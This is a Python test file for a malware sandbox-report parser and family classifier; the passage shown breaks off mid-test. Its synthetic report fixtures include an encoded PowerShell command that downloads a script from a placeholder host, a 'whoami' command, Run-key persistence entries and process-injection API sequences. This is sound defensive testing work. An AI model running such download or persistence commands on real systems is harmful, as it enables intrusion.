"""Parser, extraction, training and family-only scoring tests for the trace engine."""
from __future__ import annotations

import csv
import gzip
import hashlib
import json
import math
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from support import (
    CaptureEmitter,
    ENGINE_DIR,
    create_db,
    make_ctx,
    model_row,
    parse_protocol_lines,
)

import trace_parser
import trace_scoring
import trace_train
from context import JobError
from trace_features import TRACE_FEATURE_NAMES, TRACE_FEATURE_SCHEMA
from trace_parser import (
    MAX_REPORT_BYTES,
    TraceParseError,
    analyze_report,
    canonical_family,
    embedded_labels,
    find_consensus_file,
    iter_report_paths,
    load_consensus_labels,
    read_report_file,
    sample_sha256,
    select_label,
)
from trace_scoring import run_trace_extract, run_trace_test
from trace_train import run_train_trace

ENGINE_MAIN = ENGINE_DIR / "__main__.py"
FAMILIES = ("agenttesla", "emotet", "qakbot")


def sha(seed: str) -> str:
    return hashlib.sha256(seed.encode("utf-8")).hexdigest()


def make_call(api: str, category: str, *, status=True, repeated=0, value=None, thread_id=101, caller="0x401000"):
    return {
        "timestamp": "2026-01-01 00:00:00",
        "thread_id": thread_id,
        "caller": caller,
        "parentcaller": "0x400000",
        "category": category,
        "api": api,
        "status": status,
        "return": "0",
        "arguments": [{"name": "Arg", "value": value}] if value is not None else [],
        "repeated": repeated,
        "id": 1,
    }


def family_calls(family: str, index: int = 0):
    if family == "agenttesla":
        return [
            make_call("RegOpenKeyExW", "registry", value=r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run"),
            make_call("RegSetValueExW", "registry", value=rf"HKEY_CURRENT_USER\Software\{family}\{index}"),
            make_call("RegCloseKey", "registry"),
            make_call("CreateFileW", "filesystem", value=r"C:\Users\Public\stage.bin"),
        ]
    if family == "emotet":
        return [
            make_call("CreateProcessW", "process", value=f"cmd.exe /c powershell -enc SQBFAFgA{index}"),
            make_call("VirtualAllocEx", "memory"),
            make_call("WriteProcessMemory", "memory"),
            make_call("CreateRemoteThread", "threading"),
        ]
    if family == "qakbot":
        return [
            make_call("InternetOpenUrlA", "network", value="https://example.invalid/q"),
            make_call("HttpSendRequestA", "network", value="GET /q"),
            make_call("CreateFileW", "filesystem", value=rf"C:\Users\Analyst\AppData\Local\Temp\{index}.dll"),
            make_call("DeleteFileW", "filesystem", value=r"C:\Users\Analyst\AppData\Local\Temp\old.tmp"),
        ]
    return [make_call("CreateFileW", "filesystem", value=rf"C:\Temp\{family}-{index}.tmp")]


def default_summary():
    return {
        "files": [r"C:\Users\Public\payload.bin"],
        "read_files": [r"C:\Windows\System32\kernel32.dll"],
        "write_files": [r"C:\Users\Analyst\AppData\Local\Temp\stage.bin"],
        "delete_files": [r"C:\Users\Analyst\AppData\Local\Temp\old.tmp"],
        "keys": [r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run\\Updater"],
        "read_keys": [r"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Tcpip"],
        "write_keys": [r"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run"],
        "delete_keys": [],
        "executed_commands": [
            r"powershell -enc SQBFAFgA -c Invoke-WebRequest https://example.invalid/a.ps1"
        ],
        "resolved_apis": ["RegOpenKeyExW", "CreateProcessW"],
        "mutexes": ["Global\\UpdaterMutex"],
        "created_services": [],
        "started_services": [],
    }


def default_pe():
    return {
        "sections": [
            {
                "name": ".text",
                "entropy": "6.2",
                "characteristics": "IMAGE_SCN_CNT_CODE|IMAGE_SCN_MEM_EXECUTE|IMAGE_SCN_MEM_READ",
                "characteristics_raw": "0x60000020",
            },
            {
                "name": ".rdata",
                "entropy": "5.1",
                "characteristics": "IMAGE_SCN_CNT_INITIALIZED_DATA|IMAGE_SCN_MEM_READ",
                "characteristics_raw": "0x40000040",
            },
            {
                "name": ".data",
                "entropy": "7.4",
                "characteristics": "IMAGE_SCN_CNT_INITIALIZED_DATA|IMAGE_SCN_MEM_READ|IMAGE_SCN_MEM_WRITE|IMAGE_SCN_MEM_EXECUTE",
                "characteristics_raw": "0xe0000040",
            },
        ],
        "imports": {
            "KERNEL32.dll": {
                "dll": "KERNEL32.dll",
                "imports": [{"address": "0x1", "name": "CreateFileW"}, {"address": "0x2", "name": "VirtualAlloc"}],
            }
        },
        "imported_dll_count": 1,
        "digital_signers": [],
        "guest_signers": {"aux_signers": []},
        "overlay": {"offset": "0x100", "size": "0x200"},
        "resources": [{"name": "RC"}],
        "exports": [],
    }


def make_report(
    seed: str,
    family: str | None = None,
    *,
    calls=None,
    summary_overrides=None,
    with_pe: bool = True,
    dotnet: bool = False,
    processes=None,
    include_sha: bool = True,
    embedded: bool = True,
):
    sample = sha(seed)
    if processes is None:
        root_calls = calls if calls is not None else family_calls(family or "other", 0)
        processes = [
            {
                "process_id": 1234,
                "parent_id": 4321,
                "process_name": "sample.exe",
                "module_path": r"C:\Users\Analyst\AppData\Local\Temp\sample.exe",
                "calls": root_calls,
                "threads": [],
            },
            {
                "process_id": 2222,
                "parent_id": 1234,
                "process_name": "powershell.exe",
                "module_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "calls": [
                    make_call(
                        "CreateProcessW",
                        "process",
                        value="powershell -enc SQBFAFgA" * 2,
                        thread_id=1,
                        caller="0x402000",
                    )
                ],
                "threads": [],
            },
        ]
    summary = default_summary()
    if summary_overrides:
        summary.update(summary_overrides)
    file_entry = {
        "name": f"{seed}.exe",
        "path": r"C:\Users\Analyst\AppData\Local\Temp\sample.exe",
        "size": 12345,
        "type": "PE32 executable",
    }
    if include_sha:
        file_entry["sha256"] = sample
    if dotnet:
        file_entry["dotnet"] = {"runtime": "v4.0.30319"}
    if with_pe:
        file_entry["pe"] = default_pe()
    report = {
        "target": {"category": "file", "file": file_entry},
        "behavior": {
            "processes": processes,
            "summary": summary,
            "anomaly": [1, 2],
            "enhanced": [],
            "encryptedbuffers": [],
        },
        "signatures": [{"name": "yara_rule_should_not_leak"}],
        "CAPE": {"type": "sample", "detections": "ignored"},
    }
    if embedded and family:
        report["detections"] = [{"family": family.title()}]
        report["avclass_detection"] = family.title()
    else:
        report["detections"] = "(n/a)"
        report["avclass_detection"] = ""
    return report


def write_report(directory: Path, name: str, report: dict) -> Path:
    directory.mkdir(parents=True, exist_ok=True)
    path = directory / name
    path.write_text(json.dumps(report), encoding="utf-8")
    return path


def make_dataset(root: Path, *, per_family: int = 6, families=FAMILIES, embedded: bool = True):
    reports_dir = root / "reports"
    reports_dir.mkdir(parents=True, exist_ok=True)
    consensus = {}
    for family in families:
        for index in range(per_family):
            seed = f"{family}-{index}"
            report = make_report(seed, family, calls=family_calls(family, index), embedded=embedded)
            # Give each sample a slightly different call count so fold splits are meaningful.
            report["behavior"]["processes"][0]["calls"].append(
                make_call("Sleep", "synchronization", value=str(index + 1), thread_id=500 + index)
            )
            write_report(reports_dir, f"{seed}.json", report)
            consensus[sha(seed)] = {"avclass": family.title(), "cape": family.title()}
    if not embedded:
        consensus_path = root / "reports_consensus_label.json"
        consensus_path.write_text(json.dumps(consensus), encoding="utf-8")
    return reports_dir, consensus


class TraceTempCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory(prefix="trace-test-")
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name).resolve()
        self.workspace = self.root / "workspace"
        self.workspace.mkdir(parents=True, exist_ok=True)


# ---------------------------------------------------------------------------
# Parser and labels
# ---------------------------------------------------------------------------
class TraceParserTests(TraceTempCase):
    def test_read_report_file_hashes_raw_bytes_and_enforces_bounds(self):
        report = make_report("read-ok", "emotet")
        path = write_report(self.root, "ok.json", report)
        parsed, digest = read_report_file(path)
        self.assertEqual(parsed, report)
        self.assertEqual(digest, hashlib.sha256(path.read_bytes()).hexdigest())
        self.assertEqual(len(digest), 64)

        with self.assertRaises(TraceParseError) as caught:
            read_report_file(path, max_bytes=path.stat().st_size - 1)
        self.assertIn("above", str(caught.exception))

        bad = self.root / "bad.json"
        bad.write_text("{not json", encoding="utf-8")
        with self.assertRaises(TraceParseError) as caught:
            read_report_file(bad)
        self.assertIn("not valid JSON", str(caught.exception))

        array = self.root / "array.json"
        array.write_text("[1, 2, 3]", encoding="utf-8")
        with self.assertRaises(TraceParseError) as caught:
            read_report_file(array)
        self.assertIn("JSON object", str(caught.exception))

        unrelated = self.root / "unrelated.json"
        unrelated.write_text(json.dumps({"hello": "world"}), encoding="utf-8")
        with self.assertRaises(TraceParseError) as caught:
            read_report_file(unrelated)
        self.assertIn("does not look like", str(caught.exception))

        with self.assertRaises(TraceParseError) as caught:
            read_report_file(self.root / "missing.json")
        self.assertIn("Could not stat", str(caught.exception))

        binary = self.root / "binary.json"
        binary.write_bytes(b"\xff\xfe\x00\x01")
        with self.assertRaises(TraceParseError):
            read_report_file(binary)

    def test_analyze_report_extracts_features_summary_and_pruned_view(self):
        report = make_report("analysis-1", "emotet", dotnet=True)
        parsed = analyze_report(report, report_digest="a" * 64)
        self.assertEqual(parsed["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(parsed["feature_names"], list(TRACE_FEATURE_NAMES))
        self.assertEqual(parsed["sample_sha256"], sha("analysis-1"))
        self.assertFalse(parsed["sample_sha_derived"])
        self.assertEqual(parsed["report_sha256"], "a" * 64)
        self.assertEqual(len(parsed["features"]), 84)
        proc = parsed["summary"]["processes"]
        self.assertEqual(proc["count"], 2)
        self.assertEqual(proc["root_count"], 1)
        self.assertEqual(proc["max_depth"], 2)
        self.assertEqual(proc["max_children"], 1)
        self.assertEqual(proc["empty_call_share"], 0.0)
        self.assertEqual(proc["system_path_share"], 0.5)
        self.assertEqual(proc["user_writable_path_share"], 0.5)
        calls = parsed["summary"]["calls"]
        self.assertEqual(calls["total"], 5)
        self.assertEqual(calls["distinct_api_count"], 4)
        self.assertAlmostEqual(sum(calls["bucket_shares"].values()), 1.0, places=6)
        self.assertEqual(calls["bucket_counts"]["memory"], 2)
        self.assertEqual(calls["bucket_counts"]["process"], 2)
        self.assertEqual(calls["failed_share"], 0.0)
        # The root CreateProcessW and the child call each carry one long string argument.
        self.assertEqual(parsed["summary"]["args"]["long_string_call_share"], 0.4)
        self.assertEqual(parsed["summary"]["args"]["avg_per_call"], 0.4)
        lists = parsed["summary"]["summary_lists"]
        self.assertEqual(lists["write_files"], 1)
        self.assertEqual(lists["executed_commands"], 1)
        self.assertEqual(parsed["summary"]["summary_total"], 11)
        self.assertAlmostEqual(parsed["summary"]["summary_write_delete_share"], 3 / 11, places=6)
        self.assertAlmostEqual(parsed["summary"]["summary_command_share"], 1 / 11, places=6)
        self.assertEqual(parsed["summary"]["path"]["temp"], 2)
        self.assertEqual(parsed["summary"]["path"]["public"], 1)
        self.assertEqual(parsed["summary"]["path"]["system"], 1)
        self.assertEqual(parsed["summary"]["path"]["user_profile"], 2)
        self.assertEqual(parsed["summary"]["path"]["unc_url"], 1)
        self.assertEqual(parsed["summary"]["registry"]["entries"], 3)
        self.assertAlmostEqual(parsed["summary"]["registry"]["hkcu_share"], 2 / 3, places=6)
        self.assertAlmostEqual(parsed["summary"]["registry"]["hklm_share"], 1 / 3, places=6)
        self.assertEqual(parsed["summary"]["registry"]["autorun_hits"], 2)
        command = parsed["summary"]["command"]
        self.assertEqual(command["count"], 1)
        self.assertEqual(command["powershell_share"], 1.0)
        self.assertEqual(command["encoded_share"], 1.0)
        self.assertEqual(command["download_share"], 1.0)
        self.assertEqual(parsed["summary"]["behavior"], {"anomaly": 2, "enhanced": 0, "encryptedbuffers": 0})
        pe = parsed["summary"]["pe"]
        self.assertEqual(pe["present"], 1)
        self.assertEqual(pe["section_count"], 3)
        self.assertAlmostEqual(pe["high_entropy_section_share"], 1 / 3, places=6)
        self.assertAlmostEqual(pe["executable_section_share"], 2 / 3, places=6)
        self.assertAlmostEqual(pe["write_exec_section_share"], 1 / 3, places=6)
        self.assertEqual(pe["import_dll_count"], 1)
        self.assertEqual(pe["import_function_count"], 2)
        self.assertEqual(pe["has_overlay"], 1)
        self.assertEqual(pe["resource_count"], 1)
        self.assertEqual(pe["dotnet_present"], 1)
        self.assertEqual(parsed["features"]["pe.present"], 1.0)
        self.assertEqual(parsed["features"]["calls.total_log"], round(math.log1p(5), 6))
        self.assertEqual(parsed["warnings"], [])
        view = parsed["view"]
        self.assertEqual(view["process_count"], 2)
        self.assertEqual(view["omitted_processes"], 0)
        self.assertEqual(len(view["processes"]), 2)
        self.assertEqual(view["processes"][0]["call_count"], 4)
        self.assertEqual(view["processes"][0]["sample_calls"][0]["api"], "CreateProcessW")
        self.assertEqual(view["summary"]["write_files"]["total"], 1)
        # Pruned view must not expose label-leaking fields.
        serialized = json.dumps(view)
        self.assertNotIn("yara_rule_should_not_leak", serialized)
        self.assertNotIn("signatures", serialized)

    def test_analyze_report_handles_missing_processes_and_pe(self):
        report = {
            "target": {"file": {"name": "notpe.bin", "sha256": sha("no-pe")}},
            "behavior": {"processes": [], "summary": {}},
        }
        parsed = analyze_report(report)
        self.assertEqual(parsed["summary"]["processes"]["count"], 0)
        self.assertEqual(parsed["summary"]["calls"]["total"], 0)
        self.assertEqual(parsed["summary"]["pe"]["present"], 0)
        self.assertEqual(parsed["summary"]["pe"]["dotnet_present"], 0)
        self.assertTrue(any("No behavior.processes" in item for item in parsed["warnings"]))
        self.assertTrue(any("No target.file.pe" in item for item in parsed["warnings"]))
        self.assertTrue(all(value == 0.0 for value in parsed["features"].values()))

    def test_missing_target_sha_derives_stable_sample_hash_with_warning(self):
        report = make_report("derived", "agenttesla", include_sha=False)
        first = analyze_report(report)
        second = analyze_report(json.loads(json.dumps(report)))
        self.assertTrue(first["sample_sha_derived"])
        self.assertEqual(first["sample_sha256"], second["sample_sha256"])
        self.assertTrue(any("derived from canonical report content" in item for item in first["warnings"]))
        sample, derived = sample_sha256(report)
        self.assertTrue(derived)
        self.assertEqual(sample, first["sample_sha256"])

    def test_process_tree_depth_roots_children_and_view_limits(self):
        processes = []
        # Five levels deep: 1 -> 2 -> 3 -> 4 -> 5, plus a second root and a duplicate PID.
        for pid, ppid in ((1, 0), (2, 1), (3, 2), (4, 3), (5, 4), (6, 0)):
            processes.append({
                "process_id": pid,
                "parent_id": ppid,
                "process_name": f"p{pid}.exe",
                "module_path": rf"C:\Windows\System32\p{pid}.exe" if pid <= 3 else rf"C:\Users\Analyst\AppData\Local\Temp\p{pid}.exe",
                "calls": [make_call("CreateFileW", "filesystem", thread_id=pid, caller=f"0x{pid:x}") for _ in range(pid)],
            })
        processes.append({
            "process_id": 2,
            "parent_id": 0,
            "process_name": "duplicate.exe",
            "module_path": "",
            "calls": [],
        })
        parsed = analyze_report(make_report("tree", "agenttesla", processes=processes, with_pe=False))
        proc = parsed["summary"]["processes"]
        self.assertEqual(proc["count"], 7)
        self.assertEqual(proc["root_count"], 3)  # pid 1, pid 6 and the duplicate pid row
        self.assertEqual(proc["max_depth"], 5)
        self.assertEqual(proc["max_children"], 1)
        self.assertEqual(proc["max_calls_per_proc"], 6)
        self.assertEqual(parsed["summary"]["calls"]["total"], 21)

        many = []
        for index in range(45):
            many.append({
                "process_id": 1000 + index,
                "parent_id": 0,
                "process_name": "worker.exe",
                "module_path": "",
                "calls": [make_call("Sleep", "synchronization") for _ in range(index % 3)],
            })
        view = analyze_report(make_report("many", None, processes=many))["view"]
        self.assertEqual(view["process_count"], 45)
        self.assertEqual(len(view["processes"]), 40)
        self.assertEqual(view["omitted_processes"], 5)

    def test_summary_lists_ignore_non_strings_and_trim(self):
        overrides = {
            "files": ["C:\\a", "  ", 42, None, "C:\\b"],
            "executed_commands": [r"cmd.exe /c whoami", r"powershell -NoP -EncodedCommand AAA"],
            "keys": [r"HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run"],
        }
        parsed = analyze_report(make_report("lists", "agenttesla", summary_overrides=overrides))
        lists = parsed["summary"]["summary_lists"]
        self.assertEqual(lists["files"], 2)
        self.assertEqual(lists["executed_commands"], 2)
        command = parsed["summary"]["command"]
        self.assertEqual(command["cmd_share"], 0.5)
        self.assertEqual(command["powershell_share"], 0.5)
        self.assertEqual(command["encoded_share"], 0.5)
        # HKLM keys: the override key plus the default read_keys entry (2 of 3).
        self.assertEqual(parsed["summary"]["registry"]["hklm_share"], 2 / 3)

    def test_status_false_and_repeated_calls_are_counted(self):
        calls = [
            make_call("CreateFileW", "filesystem", status=False),
            make_call("RegOpenKeyExW", "registry", status=0, repeated=3),
            make_call("Sleep", "synchronization", status=True, repeated=1),
        ]
        parsed = analyze_report(make_report("status", None, calls=calls))
        # 3 root calls plus the default child CreateProcessW call = 4 total.
        self.assertEqual(parsed["summary"]["calls"]["total"], 4)
        self.assertAlmostEqual(parsed["summary"]["calls"]["failed_share"], 2 / 4, places=6)
        self.assertAlmostEqual(parsed["summary"]["calls"]["repeated_share"], 2 / 4, places=6)

    def test_embedded_labels_support_list_dict_and_na_string(self):
        report = make_report("labels", None)
        report["avclass_detection"] = "  AgentTesla  "
        report["detections"] = [
            {"family": "AgentTesla"},
            {"family": "agenttesla"},
            {"family": "(n/a)"},
            {"family": ""},
            {"other": "x"},
        ]
        embedded = embedded_labels(report)
        self.assertEqual(embedded["embedded_avclass"], "agenttesla")
        self.assertEqual(embedded["embedded_avclass_display"], "AgentTesla")
        self.assertEqual(embedded["embedded_cape"], ["agenttesla"])
        self.assertEqual(embedded["embedded_cape_display"], {"agenttesla": "AgentTesla"})

        report["avclass_detection"] = "(n/a)"
        report["detections"] = "(n/a)"
        embedded = embedded_labels(report)
        self.assertIsNone(embedded["embedded_avclass"])
        self.assertEqual(embedded["embedded_cape"], [])

    def test_canonical_family_excludes_empty_and_na(self):
        self.assertIsNone(canonical_family(None))
        self.assertIsNone(canonical_family(""))
        self.assertIsNone(canonical_family("   "))
        self.assertIsNone(canonical_family("(n/a)"))
        self.assertIsNone(canonical_family(" (N/A) "))
        self.assertEqual(canonical_family("  Agent\u2011Tesla  "), "agent\u2011tesla")
        self.assertEqual(canonical_family("Emotet"), "emotet")

    def test_consensus_loader_keeps_only_hex_keys_and_ignores_stats(self):
        path = self.root / "reports_consensus_label.json"
        valid = sha("c1")
        path.write_text(json.dumps({
            "stats": {"total": 10},
            "not-a-hash": {"avclass": "x"},
            valid.upper(): {"avclass": "Emotet", "cape": "emotet", "extra": 1},
            sha("c2"): {"avclass": "(n/a)", "cape": "Qakbot"},
        }), encoding="utf-8")
        loaded = load_consensus_labels(path)
        self.assertEqual(set(loaded), {valid, sha("c2")})
        self.assertEqual(loaded[valid], {"avclass": "Emotet", "cape": "emotet"})
        self.assertEqual(loaded[sha("c2")]["avclass"], "(n/a)")

        bad = self.root / "bad_labels.json"
        bad.write_text("{broken", encoding="utf-8")
        with self.assertRaises(TraceParseError):
            load_consensus_labels(bad)
        array = self.root / "array_labels.json"
        array.write_text("[]", encoding="utf-8")
        with self.assertRaises(TraceParseError):
            load_consensus_labels(array)

    def test_select_label_precedence_and_modes(self):
        consensus = {
            sha("cons-av"): {"avclass": "ConsAv", "cape": "ConsCape"},
            sha("cons-cape"): {"avclass": "(n/a)", "cape": "ConsCape"},
            sha("cons-na"): {"avclass": "(n/a)", "cape": "(n/a)"},
        }
        embedded_report = make_report("emb", "EmbeddedFam")
        # auto: consensus avclass wins over embedded avclass
        choice = select_label(embedded_report, sha("cons-av"), consensus=consensus)
        self.assertEqual((choice["label"], choice["label_source"]), ("consav", "consensus_avclass"))
        self.assertEqual(choice["label_display"], "ConsAv")
        # auto: embedded avclass wins over consensus cape
        choice = select_label(embedded_report, sha("cons-cape"), consensus=consensus)
        self.assertEqual((choice["label"], choice["label_source"]), ("embeddedfam", "embedded_avclass"))
        self.assertEqual(choice["label_display"], "Embeddedfam")
        # auto: embedded CAPE still wins over consensus cape when no avclass exists
        no_av = make_report("emb2", "EmbeddedFam")
        no_av["avclass_detection"] = ""
        choice = select_label(no_av, sha("cons-cape"), consensus=consensus)
        self.assertEqual((choice["label"], choice["label_source"]), ("embeddedfam", "embedded_cape_primary"))
        self.assertEqual(choice["label_display"], "Embeddedfam")
        # auto: consensus cape is the last resort when nothing embedded exists
        no_embedded = make_report("emb3", None)
        choice = select_label(no_embedded, sha("cons-cape"), consensus=consensus)
        self.assertEqual((choice["label"], choice["label_source"]), ("conscape", "consensus_cape"))
        self.assertEqual(choice["label_display"], "ConsCape")
        # auto: embedded cape when no consensus/avclass entry matches
        choice = select_label(no_av, sha("unknown"), consensus=consensus)
        self.assertEqual((choice["label"], choice["label_source"]), ("embeddedfam", "embedded_cape_primary"))

        # Mode-specific selection
        choice = select_label(embedded_report, sha("cons-av"), consensus=consensus, label_source="cape")
        self.assertEqual((choice["label"], choice["label_source"]), ("conscape", "consensus_cape"))
        no_labels = make_report("emb4", None)
        choice = select_label(no_labels, sha("cons-na"), consensus=consensus, label_source="auto")
        self.assertIsNone(choice["label"])
        self.assertIsNone(choice["label_source"])
        choice = select_label(embedded_report, sha("cons-av"), consensus=consensus, label_source="embedded")
        self.assertEqual((choice["label"], choice["label_source"]), ("embeddedfam", "embedded_avclass"))
        choice = select_label(embedded_report, sha("cons-av"), consensus=None, label_source="avclass")
        self.assertEqual(choice["label"], "embeddedfam")
        with self.assertRaises(ValueError):
            select_label(embedded_report, sha("x"), label_source="bogus")

    def test_consensus_entry_matches_lower_and_upper_keys(self):
        consensus = {sha("x"): {"avclass": "A", "cape": "B"}}
        parsed = analyze_report(make_report("x", None))
        sample = parsed["sample_sha256"]
        choice = select_label(make_report("x", None), sample.upper(), consensus=consensus)
        self.assertEqual(choice["label"], "a")
        self.assertEqual(choice["label_source"], "consensus_avclass")

    def test_iter_report_paths_excludes_consensus_and_sorts_recursively(self):
        reports_dir = self.root / "collected"
        (reports_dir / "sub").mkdir(parents=True)
        write_report(reports_dir, "b.json", make_report("b", None))
        write_report(reports_dir, "a.json", make_report("a", None))
        write_report(reports_dir / "sub", "c.json", make_report("c", None))
        (reports_dir / "notes.txt").write_text("ignore", encoding="utf-8")
        self.assertIsNone(find_consensus_file(reports_dir))
        consensus_path = reports_dir / "reports_consensus_label.json"
        consensus_path.write_text("{}", encoding="utf-8")
        (reports_dir / "sub" / "reports_consensus_label.json").write_text("{}", encoding="utf-8")
        paths = iter_report_paths(reports_dir)
        self.assertEqual([str(p.relative_to(reports_dir)) for p in paths], ["a.json", "b.json", "sub\\c.json"])
        flat = iter_report_paths(reports_dir, recursive=False)
        self.assertEqual([p.name for p in flat], ["a.json", "b.json"])
        self.assertEqual(find_consensus_file(reports_dir), consensus_path)
        self.assertEqual(find_consensus_file(reports_dir / "a.json"), consensus_path)
        # A reports folder finds the consensus file in its parent directory.
        nested = self.root / "volume"
        write_report(nested / "reports", "d.json", make_report("d", None))
        (nested / "reports_consensus_label.json").write_text("{}", encoding="utf-8")
        self.assertEqual(find_consensus_file(nested / "reports"), nested / "reports_consensus_label.json")


# ---------------------------------------------------------------------------
# Extraction
# ---------------------------------------------------------------------------
class TraceExtractTests(TraceTempCase):
    def test_single_extract_works_without_any_database_or_model(self):
        report = make_report("single-1", "agenttesla")
        path = write_report(self.root, "single.json", report)
        ctx = make_ctx(self.root, kind="trace_extract", payload={"path": str(path)}, db_path=self.root / "no.db")
        result = run_trace_extract(ctx)
        self.assertEqual(result["mode"], "single")
        self.assertEqual(result["kind"], "trace_analysis")
        self.assertEqual(result["file_name"], "single.json")
        self.assertEqual(result["file_size"], path.stat().st_size)
        self.assertEqual(result["sample_sha256"], sha("single-1"))
        self.assertEqual(result["report_sha256"], hashlib.sha256(path.read_bytes()).hexdigest())
        self.assertEqual(result["label"], "agenttesla")
        self.assertEqual(result["label_source"], "embedded_avclass")
        self.assertEqual(result["labels"]["selected"], "agenttesla")
        self.assertEqual(result["labels"]["source_mode"], "auto")
        self.assertEqual(result["feature_schema"], TRACE_FEATURE_SCHEMA)
        self.assertEqual(len(result["features"]), 84)
        self.assertTrue(result["family_only"])
        self.assertNotIn("verdict", result)
        self.assertIn("summary", result)
        self.assertIn("view", result)
        phases = ctx.emit.of_type("phase")
        self.assertEqual(phases[-1]["phase"], "complete")
        self.assertEqual(phases[-1]["progress"], 1.0)
        messages = [event["message"] for event in ctx.emit.of_type("log")]
        self.assertTrue(any("Parsed single.json" in message for message in messages))

    def test_single_extract_rejects_bad_inputs(self):
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={}))
        self.assertIn("No Trace input path", str(caught.exception))

        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(self.root / "absent.json")}))
        self.assertIn("not found", str(caught.exception))

        archive = self.root / "volume.7z"
        archive.write_bytes(b"7z\xbc\xaf\x27\x1c")
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(archive)}))
        self.assertIn("7z", str(caught.exception))
        self.assertIn("infected", str(caught.exception))

        text = self.root / "notes.txt"
        text.write_text("hello", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(text)}))
        self.assertIn("raw CAPE JSON", str(caught.exception))

        bad = self.root / "bad.json"
        bad.write_text("{broken", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(bad)}))
        self.assertIn("not valid JSON", str(caught.exception))

        good = write_report(self.root, "good.json", make_report("good", "emotet"))
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(good), "label_source": "nope"}))
        self.assertIn("Unsupported label_source", str(caught.exception))

    def test_folder_extract_uses_consensus_labels_and_counts_skips(self):
        dataset_root = self.root / "consensus_run"
        reports_dir, _ = make_dataset(dataset_root, per_family=2, embedded=False)
        # Add a broken report and an archive to exercise accounting.
        (reports_dir / "broken.json").write_text("{oops", encoding="utf-8")
        (reports_dir / "volume.7z").write_bytes(b"7z-ignored")
        ctx = make_ctx(self.root, kind="trace_extract", payload={"path": str(reports_dir)})
        result = run_trace_extract(ctx)
        self.assertEqual(result["mode"], "folder")
        self.assertEqual(result["kind"], "trace_analysis_batch")
        self.assertEqual(result["total_files"], 7)  # consensus json + 6 reports + broken
        self.assertEqual(result["processed"], 6)
        self.assertEqual(result["failed"], 1)
        self.assertEqual(result["skipped_oversized"], 0)
        self.assertEqual(result["omitted"], 0)
        self.assertEqual(result["unlabeled"], 0)
        self.assertEqual(result["label_counts"], {"agenttesla": 2, "emotet": 2, "qakbot": 2})
        self.assertTrue(result["consensus_labels_used"])
        self.assertEqual(len(result["analyses"]), 6)
        self.assertTrue(all(item["label_source"] == "consensus_avclass" for item in result["analyses"]))
        self.assertEqual(result["errors"][0]["file"], "broken.json")
        self.assertTrue(any(".7z archive(s) are present" in item for item in result["warnings"]))
        self.assertTrue(any("failed to parse" in item for item in result["warnings"]))
        self.assertFalse(any("No reports_consensus_label.json" in item for item in result["warnings"]))
        self.assertTrue(result["analyses"][0]["relative_path"].endswith(".json"))
        progress = [event for event in ctx.emit.of_type("progress")]
        self.assertTrue(progress)
        self.assertAlmostEqual(progress[-1]["progress"], 0.92, places=4)

    def test_folder_extract_warns_when_consensus_file_absent_and_honors_max_files(self):
        dataset_root = self.root / "no_consensus"
        dataset_root.mkdir()
        reports_dir = dataset_root / "reports"
        for index in range(3):
            write_report(reports_dir, f"r{index}.json", make_report(f"nc-{index}", "agenttesla" if index else None))
        ctx = make_ctx(self.root, kind="trace_extract", payload={"path": str(reports_dir), "max_files": 2})
        result = run_trace_extract(ctx)
        self.assertEqual(result["total_files"], 3)
        self.assertEqual(result["selected_files"], 2)
        self.assertEqual(result["omitted"], 1)
        self.assertEqual(result["processed"], 2)
        self.assertTrue(any("No reports_consensus_label.json" in item for item in result["warnings"]))
        self.assertEqual(result["label_counts"], {"agenttesla": 1})
        self.assertEqual(result["unlabeled"], 1)

    def test_folder_extract_skips_oversized_reports_and_errors_when_none_parse(self):
        dataset_root = self.root / "oversize"
        reports_dir = dataset_root / "reports"
        small = write_report(reports_dir, "small.json", make_report("small", "agenttesla"))
        # Force one padded-but-valid JSON report above a patched bound.
        padded = make_report("large", "emotet")
        padded["padding"] = "x" * 4096
        big = write_report(reports_dir, "large.json", padded)
        with mock.patch.object(trace_scoring, "MAX_REPORT_BYTES", small.stat().st_size + 10):
            result = run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(reports_dir)}))
        self.assertEqual(result["processed"], 1)
        self.assertEqual(result["skipped_oversized"], 1)
        self.assertEqual(result["failed"], 0)
        self.assertTrue(any("exceeded the size bound" in item for item in result["warnings"]))
        self.assertEqual(result["errors"][0]["file"], "large.json")

        empty = self.root / "empty"
        empty.mkdir()
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(empty)}))
        self.assertIn("No JSON report files", str(caught.exception))

        only_bad = self.root / "only_bad"
        only_bad.mkdir()
        (only_bad / "a.json").write_text("{}", encoding="utf-8")
        with self.assertRaises(JobError) as caught:
            run_trace_extract(make_ctx(self.root, kind="trace_extract", payload={"path": str(only_bad)}))
        self.assertIn("No usable WinMET/MALVADA reports", str(caught.exception))

    def test_explicit_consensus_path_and_label_source_modes(self):
        reports_dir = self.root / "explicit" / "reports"
        reports_dir.mkdir(parents=True)
        report = make_report("explicit-1", "EmbeddedAv")
        report["detections"] = [{"family": "EmbeddedCape"}]
        path = write_report(reports_dir, "one.json", report)
        labels = self.root / "elsewhere.json"
        labels.write_text(json.dumps({sha("explicit-1"): {"avclass": "ConsAv", "cape": "ConsCape"}}), encoding="utf-8")
